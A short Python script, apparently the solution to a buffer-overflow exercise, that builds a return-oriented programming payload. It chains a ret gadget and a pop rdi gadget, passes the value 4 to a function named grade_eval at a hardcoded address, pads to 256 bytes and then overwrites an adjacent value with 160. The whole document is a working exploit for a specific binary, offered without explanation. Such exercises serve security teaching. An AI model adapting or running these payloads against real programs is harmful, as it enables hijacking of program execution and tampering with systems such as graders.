import struct
import sys

def pack(x):
	return struct.pack("<Q",x)

ret = 0x4018a4
pop_rdi = 0x4018a3
grade_eval = 0x401677

frame = pack(0x4242424242424242)
frame += pack(ret)+pack(pop_rdi)+pack(4)+pack(grade_eval)
payload = frame + b"A"*(256-len(frame))
payload += struct.pack("<i",160)
payload += b"\n"

sys.stdout.buffer.write(payload)
